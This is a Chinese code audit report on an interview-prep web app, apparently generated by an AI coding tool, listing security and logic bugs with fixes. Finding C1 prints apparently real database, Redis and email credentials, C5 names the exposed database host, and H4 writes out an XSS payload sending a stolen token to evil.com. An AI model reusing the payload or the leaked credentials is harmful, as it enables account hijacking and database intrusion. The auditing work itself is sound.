# 面试准备网站 — 代码审计与 Bug 测试报告

> 测试日期：2026-06-08  
> 测试范围：Backend (Spring Boot + Java 17) + Frontend (Vue 3 + Vite)  
> 测试方法：全量代码静态审计 + 逻辑推导

---

## 一、问题分级总览

| 等级 | 数量 | 说明 |
|------|------|------|
| 严重 | 5 | 安全漏洞 / 凭据泄露 / 数据泄露 / 无法开发 |
| 高危 | 5 | 功能异常 / 丢失任务 / 超时不一致 |
| 中等 | 5 | 一致性风险 / 计数异常 / 资源未释放 |
| 低级 | 5 | 代码健壮性 / 边界条件 / 内存泄漏 |

---

## 二、严重问题 (CRITICAL)

### C1. application.yml 硬编码生产环境全部凭据

**文件**: `Backend/src/main/resources/application.yml`

**现象**:
- 数据库密码 `P2ZAxpZZays8Xhx7`
- Redis 密码 `wang123456`
- 邮箱授权码 `wfoxbntplrlybfgc`
- DeepSeek API Key `${DEEPSEEK_API_KEY}`
- 智谱 API Key `${ZHIPU_API_KEY}`

以上全部以明文默认值写入配置文件。虽然可通过环境变量覆盖，但默认值本身就是**真实的生产凭据**。任何拿到代码仓库访问权限的人均可直接连接生产数据库、Redis、邮件服务和 AI API。

**风险评估**: 凭据泄露 → 数据库被拖库 / AI API 被盗刷 / 邮件服务被滥用

**修复建议**:
```yaml
# 移除所有默认值，强制从环境变量读取
spring:
  datasource:
    password: ${DB_PASSWORD}  # 无默认值，启动即报错
  data:
    redis:
      password: ${REDIS_PASSWORD}
deepseek:
  api-key: ${DEEPSEEK_API_KEY}
```
然后立即轮换所有已泄露的凭据。

---

### C2. DeepSeek SSE 原始行以 INFO 级别全量写入日志

**文件**: `DeepSeekService.java` 第 355 行

```java
.doOnNext(line -> log.info("DeepSeek raw SSE line: {}", line))
```

**现象**: 每次流式面试的**所有 SSE 数据行**均以 INFO 级别写入日志，包含：
- 用户的面试回答（项目经历、技术短板）
- AI 的点评内容（针对用户弱点的评价）
- 追问内容

这些数据本质上是一对一的面试心理评估，涉及用户隐私。落入日志文件后，任何有日志读取权限的人都能查看。

**风险评估**: 用户隐私泄露，可能涉及合规问题（《个人信息保护法》）

**修复建议**:
```java
// 选项一：降级为 DEBUG
.doOnNext(line -> log.debug("DeepSeek raw SSE line: {}", line))

// 选项二：直接删除该行（推荐）
// 删除 .doOnNext(...) 调用
```

---

### C3. JWT Token 存储在 localStorage，可被 XSS 窃取

**文件**: `Front/src/utils/guard.ts` 第 4-9 行

```typescript
export function getAuthToken(): string {
  return localStorage.getItem(TOKEN_KEY) || ''
}
export function setAuthToken(token: string) {
  localStorage.setItem(TOKEN_KEY, token)
}
```

**现象**: Token 持久化在 localStorage 中。localStorage 可被**任意同源 JavaScript** 读取（包括通过 XSS 注入的脚本）。考虑到面试页面需要渲染 markdown 内容（AI 面试官回复），存在以下攻击链路：

```
用户输入 → AI 返回含恶意脚本的 markdown → markdown 渲染器执行 → 读取 localStorage token → 发送到攻击者服务器
```

**风险评估**: 账户劫持，攻击者可以任意用户身份操作

**修复建议**:
1. 后端将 token 设为 `httpOnly` cookie（`Sa-Token` 配置 `is-read-cookie: true`）
2. 添加 `SameSite=Strict` 属性
3. 同时在前端添加 CSP 头限制脚本来源

---

### C4. HSTS 头无条件对所有环境生效，阻断本地开发

**文件**: `SecurityHeadersFilter.java` 第 27 行

```java
httpResponse.setHeader("Strict-Transport-Security", "max-age=31536000; includeSubDomains");
```

**现象**: 该过滤器对所有请求（包括 `http://localhost:*`）返回 HSTS 头，且 `max-age` 为 1 年（31,536,000 秒）。后果：
- 浏览器首次访问本地 `http://localhost:5173` 后，会将 `localhost` 域名永久记录为"仅 HTTPS"
- 之后所有本地 HTTP 请求被浏览器**强制升级为 HTTPS**（`307 Internal Redirect`）
- 本地开发服务器（Vite dev server / Spring Boot）不支持 HTTPS → 页面完全打不开
- 清除浏览器 HSTS 缓存 (`chrome://net-internals/#hsts`) 才能恢复

**风险评估**: 开发者无法在本地调试，阻塞所有前端开发工作

**修复建议**:
```java
// 仅在生产环境启用 HSTS
@Value("${spring.profiles.active:dev}")
private String profile;

// 在 filter 中判断
if ("prod".equals(profile)) {
    httpResponse.setHeader("Strict-Transport-Security",
        "max-age=31536000; includeSubDomains");
}
```

---

### C5. MySQL 3306 端口直接暴露在公网

**文件**: `application.yml` 第 12 行

```yaml
url: jdbc:mysql://106.53.9.56:3306/interviewmaster?...&useSSL=true
```

**现象**: 数据库地址 `106.53.9.56` 是公网 IP，MySQL 的 3306 端口直接对公网开放。即使启用了 SSL 传输加密，MySQL 服务本身仍暴露在暴力破解和漏洞利用的风险下。

**风险评估**: 数据库被爆破或利用 MySQL 漏洞直接访问

**修复建议**:
1. 将 MySQL 绑定到内网 IP（`bind-address = 10.x.x.x`）
2. 后端服务器通过 VPC 内网或 SSH 隧道连接
3. 在云防火墙中将 3306 端口对公网关闭

---

## 三、高危问题 (HIGH)

### H1. SSE 流式超时链路不一致：DeepSeek 30s vs SseEmitter 120s

**文件**:
- `DeepSeekService.java` 第 353 行: `.timeout(Duration.ofSeconds(30))`
- `InterviewService.java` 第 498 行: `new SseEmitter(120000L)`

**现象**: DeepSeek 流式 API 调用在 Reactor 层面设置了 **30 秒超时**（若 30 秒内无新数据则断开），但返回给前端的 SseEmitter 设置了 **120 秒超时**。

当 AI 响应较慢（思考时间超过 30 秒不产生 token）：
1. DeepSeek WebClient 超时 → `Flux` 发 onError
2. `handleStreamError` 用 fallback 模板生成回复
3. 用户在 UI 上仍看到"等待中"的 typing 动画（SSE 未超时）
4. 用户体验：等待很久后收到一个模板回复，AI 点评丢失

**修复建议**:
```java
// DeepSeekService.streamRawCompletion
.timeout(Duration.ofSeconds(110))  // 与 SseEmitter 120s 保持安全间距
```

---

### H2. streamAnswer 中 turn lock 在成功路径未释放

**文件**: `InterviewService.java` 第 461-583 行

**现象**: streamAnswer 方法中通过 SETNX 获取分布式锁（TTL 30s），但仅在其 `catch(Exception)` 块（setup 阶段异常）中 `delete(turnLockKey)`。正常流程中 emitter 立即返回给 Spring MVC，锁依赖 30 秒过期。

```java
Boolean lockAcquired = ...setIfAbsent(turnLockKey, "1", Duration.ofSeconds(30));

try {
    // ... 持久化用户消息、构建 AI prompt ...
    return emitter;  // ← 返回后，turnLockKey 仍存在
} catch (Exception ex) {
    stringRedisTemplate.delete(turnLockKey);  // 仅 setup 异常时释放
    throw ex;
}
```

**影响**: 若 AI 在 5 秒内完成回复，后续 25 秒内同一 turn 的合法重试会被拒绝（收到"该轮次正在处理中"错误）。

**修复建议**: 在 `finishStreamedMessage` / `handleStreamError` / `handleStreamTimeout` 三个回调中，均加入 `stringRedisTemplate.delete(turnLockKey)` 调用。

---

### H3. 异步面试评估在队列满时被静默丢弃

**文件**: `InterviewService.java` 第 83-86 行 + 第 644 行

```java
private static final ThreadPoolExecutor ASYNC_EXECUTOR = new ThreadPoolExecutor(
    2, 4, 60L, TimeUnit.SECONDS,
    new LinkedBlockingQueue<>(20),
    new ThreadPoolExecutor.AbortPolicy());  // ← 拒绝策略：抛异常

// 调用处：
} catch (RejectedExecutionException ex) {
    log.warn("Async evaluation rejected (pool full), sessionId={}", sessionId);
}
```

**现象**: 线程池最多容纳 4（max pool）+ 20（队列）= 24 个并发任务。第 25 个评估请求被 `AbortPolicy` 直接抛 `RejectedExecutionException`，调用处静默吞掉。

**影响**: 用户结束面试后永远等不到评估结果。前端 `fetchEvaluation()` 在第 370-371 行超时后只显示一个提示，用户实际上需要手动去历史记录中重新触发评估。

**修复建议**:
```java
// 方案一：改用 CallerRunsPolicy，由主线程执行（降低吞吐但不丢任务）
new ThreadPoolExecutor.AbortPolicy()  →  new ThreadPoolExecutor.CallerRunsPolicy()

// 方案二：拒绝时向用户返回友好提示
// 在 finishSession 中将评估任务 ID 持久化，若被拒绝则标记为 PENDING，后续通过定时任务补偿
```

---

### H4. 缺少 Content-Security-Policy 头

**文件**: `SecurityHeadersFilter.java`

**现象**: 安全头中设置了 `X-Content-Type-Options`, `X-Frame-Options`, `X-XSS-Protection`，但缺失最重要的 **Content-Security-Policy** 头。

本应用的核心功能之一是**面试 AI 回复的 markdown 渲染**。markdown 可以内嵌 HTML（`<script>`, `<img onerror>` 等），如果 markdown 渲染库未做 strict sanitization，攻击向量如下：

```
攻击者在面试回答中注入: <img src=x onerror="fetch('https://evil.com?t='+localStorage.getItem('im_token'))">
↓
AI 将这段内容包装后返回（或用户直接输入）
↓
前端 markdown 渲染器输出原始 HTML
↓
onerror 触发 → token 被窃取
```

**修复建议**:
```java
httpResponse.setHeader("Content-Security-Policy",
    "default-src 'self'; " +
    "script-src 'self'; " +
    "style-src 'self' 'unsafe-inline'; " +
    "img-src 'self' data: https:; " +
    "connect-src 'self' https://api.deepseek.com; " +
    "frame-ancestors 'none'; " +
    "base-uri 'self'; " +
    "form-action 'self'");
```

---

### H5. 用户输入字段无长度限制

**文件**: `SubmitInterviewAnswerRequest.java`, `CreateInterviewSessionRequest.java`, `ResumeOptimizeRequest.java` 等所有 Request DTO

**现象**: 所有接收用户输入的 DTO 中，`content`, `jdText`, `resumeText`, `algorithmDirection` 等 String 字段均无 `@Size` 或 `@Length` 限制。

**影响**:
1. 用户可发送超大（如 50MB）text 内容，消耗服务器内存
2. AI API 调用按 token 计费 —— 超大输入直接烧钱
3. Redis 存储的 session hash 中包含这些内容，超大 value 可能导致 Redis 阻塞

**修复建议**:
```java
// SubmitInterviewAnswerRequest
@NotBlank
@Size(max = 10000, message = "回答内容不能超过10000字")
private String content;

// CreateInterviewSessionRequest
@Size(max = 50000, message = "JD文本不能超过50000字")
private String jdText;

// ResumeOptimizeRequest
@NotBlank
@Size(max = 20000, message = "简历内容不能超过20000字")
private String resumeText;
```

---

## 四、中等问题 (MEDIUM)

### M1. 创建面试会话时额外配额扣减与后续操作非同一事务

**文件**: `InterviewService.java` 第 115-127 行

```java
// MySQL: 扣减额外配额
boolean consumedExtra = userMapper.decrementExtraInterviewQuota(userId) > 0;
if (!consumedExtra) {
    // Redis: 递增每日计数
    Long dailyCount = redisUtil.incrementWithExpiry(dailyKey, Duration.ofDays(1));
    ...
}
// Redis: 递增全局 session ID
Long sessionId = stringRedisTemplate.opsForValue().increment(SESSION_ID_KEY);
```

**现象**: 上述操作跨越 MySQL 和 Redis 两个数据源，无法被一个事务包裹。如果 `decrementExtraInterviewQuota` 成功（额外配额 -1），但后续流程（如 `generateOpeningQuestion` 调用 AI 超时）抛异常，**用户的额外配额已被扣除但会话未创建**。

**修复建议**: 将会话创建的重操作（AI 调用）前移完成后，再执行配额扣减；或先校验参数、调用 AI 生成开场白，成功后再扣配额。

---

### M2. 简历优化每日额度回退可能产生负计数

**文件**: `InterviewService.java` 第 774-776 行

```java
if (resumeText == null || resumeText.isBlank()) {
    if (!consumedExtra && dailyKey != null) {
        stringRedisTemplate.opsForValue().decrement(dailyKey);
    }
    throw new BusinessException(400, "简历内容不能为空");
}
```

**现象**: 如果 `dailyKey` 已被之前的操作清零或过期后重建，decrement 会将其值变为 -1。下一次 increment 操作将值从 -1 变为 0，因为 `INCR` 返回 0 ≠ 1，所以不会设置 TTL。虽然逻辑上最终可自愈，但计数器短暂为负值属于数据异常。

**修复建议**:
```java
// 使用 Lua 脚本确保不会减到负数
String lua = "local v = redis.call('GET', KEYS[1]) " +
             "if v and tonumber(v) > 0 then " +
             "  return redis.call('DECR', KEYS[1]) " +
             "else return 0 end";
```

---

### M3. Sa-Token 登录 (Redis) 与 lastLoginAt 更新 (MySQL) 非原子操作

**文件**: `AuthService.java` 第 159-167 行

```java
StpUtil.login(user.getId());          // ① Redis: 创建 Sa-Token session
// ...
userMapper.updateById(update);         // ② MySQL: 更新 lastLoginAt
return Map.of("token", token, ...);
```

**现象**: `@Transactional` 仅保护 ②，① 是 Redis 操作不受 Spring 事务管理。如果 ② 抛异常导致事务回滚，Redis 中已经有有效的登录 session（用户能正常请求 API），但 `lastLoginAt` 未更新。

**修复建议**: 这种情况的实际影响很小（`lastLoginAt` 是非关键字段），可以接受。若需严格一致，可将 `lastLoginAt` 也存入 Redis session 中，或改用 Sa-Token 的 `setLoginId()` 额外数据。

---

### M4. 注册 IP 限流在参数校验之前执行

**文件**: `AuthService.java` 第 76-78 行

```java
Long ipAttempts = redisUtil.incrementWithExpiry(ipKey, REGISTER_IP_WINDOW);
if (ipAttempts != null && ipAttempts > MAX_REGISTER_IP_ATTEMPTS) {
    throw new BusinessException("注册操作过于频繁，请1小时后再试");
}
// 之后才校验 username/email 是否为空、是否已存在...
```

**现象**: IP 计数器 INCR 在所有参数校验**之前**。如果攻击者反复提交已知存在的用户名/邮箱，每次都会：
1. INCR IP 计数器
2. 触发"用户名或邮箱已被注册"错误
3. IP 计数器累积到 3 次后，该 IP 下正常用户 1 小时内无法注册

这是一种**拒绝服务漏洞**——攻击者无需知道任何凭据，仅凭已知的用户名/邮箱即可对同 IP（如公司/学校 NAT 出口）的用户发起注册拒绝服务。

**修复建议**: 将 IP 计数器的 INCR 移到参数校验**之后**（至少移到 `existsByUsername` / `existsByEmail` 校验之后）。

---

### M5. SSE 流取消时 Reactor Disposable 清理路径不完整

**文件**: `InterviewService.java` 第 505-583 行

**现象**: `Disposable disposable = deepSeekService.streamRawCompletion(...).subscribe(...)` 创建的订阅，只在 `emitter.onCompletion` / `emitter.onError` 回调中 dispose。但如果 emitter 在**不同线程**中触发完成（例如 `SseEmitter.send()` 内部抛出异步异常），`disposable.dispose()` 可能不会被调用。

**修复建议**: 将 `disposable` 的清理也加入 `emitter.onTimeout` 回调（已有），并在 `FlatMap` 的 `doFinally` 中确认取消状态：

```java
.deepSeekService.streamRawCompletion(...)
    .doFinally(signalType -> {
        if (!completed.get()) {
            log.warn("Stream terminated with signal={} before completion", signalType);
        }
    })
```

---

## 五、低级问题 (LOW)

### L1. streamAnswer 中对话历史被重复查询

**文件**: `InterviewService.java` 第 492 行

```java
String conversationHistory = buildConversationHistory(userId, sessionId);
```

在 `streamAnswer` 中调用了 `buildConversationHistory`（遍历全部消息构建文本），而后在 `finishStreamedMessage` 回调中又单独查询消息列表。虽然数据量小（最多几十条消息），但两次 Redis 查询可以合并为一次。

**修复建议**: 将 `conversationHistory` 和 `messages` 一起在 streamAnswer 主流程中查询，传递给 finishStreamedMessage 使用。

---

### L2. PDF 下载函数 Blob URL 清理可能被跳过

**文件**: `Front/src/api/modules/interview.ts` 第 334-351 行

```typescript
const downloadUrl = window.URL.createObjectURL(blob)
const a = document.createElement('a')
a.href = downloadUrl
a.download = `interview-report-${sessionId}.pdf`
document.body.appendChild(a)  // 可能抛异常
a.click()
a.remove()
window.URL.revokeObjectURL(downloadUrl)  // 前面抛异常则跳过了
```

**修复建议**:
```typescript
const downloadUrl = window.URL.createObjectURL(blob)
try {
  const a = document.createElement('a')
  a.href = downloadUrl
  a.download = `interview-report-${sessionId}.pdf`
  document.body.appendChild(a)
  a.click()
  a.remove()
} finally {
  window.URL.revokeObjectURL(downloadUrl)
}
```

---

### L3. PracticeService.findNextQuestionIndex 全部做完时回绕逻辑

**文件**: `PracticeService.java` 第 484-495 行

```java
private int findNextQuestionIndex(List<Question> questions, Set<Long> doneIdSet) {
    // ...
    return 0;  // 所有题目做完了，回到第一题
}
```

**现象**: 当用户刷完模块内所有题目后，`getNextQuestion` 返回索引 0（第一题）。`buildPracticeQuestionResponse` 计算进度百分比时可能显示 "N/N"（100%），但 CTA 按钮仍为"继续练习"。用户体验上：系统提示"已完成"的同时又展示第一题，逻辑矛盾。

**修复建议**: 在调用层判断，若 `findNextQuestionIndex` 返回 0 且所有题目已做，应返回一个"已完成"状态，由前端弹出完成提示。

---

### M4（旧编号）/ L4. calcConsecutiveReviewDays 循环安全问题

**文件**: `MistakeService.java` 第 280-311 行

```java
while (totalChecked < 365) {  // 理论上最多 365 次迭代
    List<String> keys = new ArrayList<>(batchSize);
    for (int i = 0; i < batchSize && totalChecked + i < 365; i++) {
        keys.add("user:mistakes:review:" + userId + ":" + cursor.minusDays(i));
    }
    ...
}
```

**现象**: 该循环最多执行 13 次（每次 30 个 key，365/30≈13），性能尚可。但存在两个隐患：
1. 若 `multiGet` 因 Redis 不可用返回 null，会提前 break —— 结果是连续天数计算为 0
2. `cursor.minusDays(i)` 在循环中被调用 365 次，使用 `java.time.LocalDate` 无性能问题

**修复建议**: 当前实现可接受。若 Redis 不可用，降级查询 MySQL（已有 `buildCheckinSet` 的降级逻辑但此处未复用）。可将两个查询路径统一。

---

### L5. loginInProgress 为模块级全局可变状态

**文件**: `Front/src/api/client.ts` 第 14 行

```typescript
let loginInProgress = false
export function setLoginInProgress(v: boolean) {
  loginInProgress = v
}
```

**现象**: `loginInProgress` 是模块级变量，在单页面应用中全局唯一。如果有多个组件/标签页同时触发登录流程（极端场景），该标志可能被错误共享。

**修复建议**: 当前使用场景（`AuthStore.doLogin` 中 `try/finally` 管理）基本安全。可作为低优先级优化，改为使用 sessionStorage 或完全移除该标志（通过 HTTP 状态码 401 的 error body 中的 message 区分"未登录"和"密码错误"）。

---

## 六、安全加固检查清单

| 检查项 | 状态 | 备注 |
|--------|------|------|
| 凭据硬编码 | 严重 | 见 C1 |
| 日志敏感信息 | 严重 | 见 C2 |
| Token 存储方式 | 严重 | 见 C3 |
| HSTS 环境控制 | 严重 | 见 C4 |
| 数据库公网暴露 | 严重 | 见 C5 |
| CSP 头 | 缺失 | 见 H4 |
| 输入长度限制 | 缺失 | 见 H5 |
| XSS 防护 | 部分 | 有 `X-XSS-Protection: 0`，依赖前端 markdown 渲染库的 sanitization |
| CSRF 防护 | 缺失 | Sa-Token 未启用 CSRF token 校验 |
| API 限流 | 部分 | 登录/注册有，面试创建无独立限流 |
| 密码强度 | 弱 | `RegisterRequest` 未强制密码复杂度 |
| SQL 注入 | 安全 | 使用 MyBatis-Plus 参数化查询 + 注解 SQL |
| CORS | 安全 | 白名单模式，未使用通配符 |

---

## 七、修复优先级建议

| 优先级 | 问题编号 | 预估工时 | 修复方案摘要 |
|--------|---------|---------|-------------|
| P0 | C1 | 1h | 移除所有默认凭据值 + 轮换已泄露凭据 |
| P0 | C2 | 5min | 删除或降级 `log.info` 行 |
| P0 | C5 | 运维 | 关闭公网 3306，改用内网或 SSH 隧道 |
| P1 | C4 | 30min | HSTS 按 profile 条件启用 |
| P1 | H1 | 10min | 统一 DeepSeek 流式超时为 110s |
| P1 | H4 | 30min | 添加 CSP 头 |
| P1 | H5 | 1h | 为所有 Request DTO 添加 @Size |
| P1 | C3 | 2h | Token 迁移至 httpOnly cookie |
| P2 | H2 | 1h | 在流式完成回调中释放 turn lock |
| P2 | H3 | 30min | 修改线程池拒绝策略或添加补偿任务 |
| P2 | M1-M5 | 3h | 事务边界调整、计数器安全、清理路径 |
| P3 | L1-L5 | 2h | 代码健壮性改进 |

---

*报告由 Claude Code 自动生成，基于对全部后端 Service/Controller/Config 和前端 Store/API/Utils 的完整代码审计。*
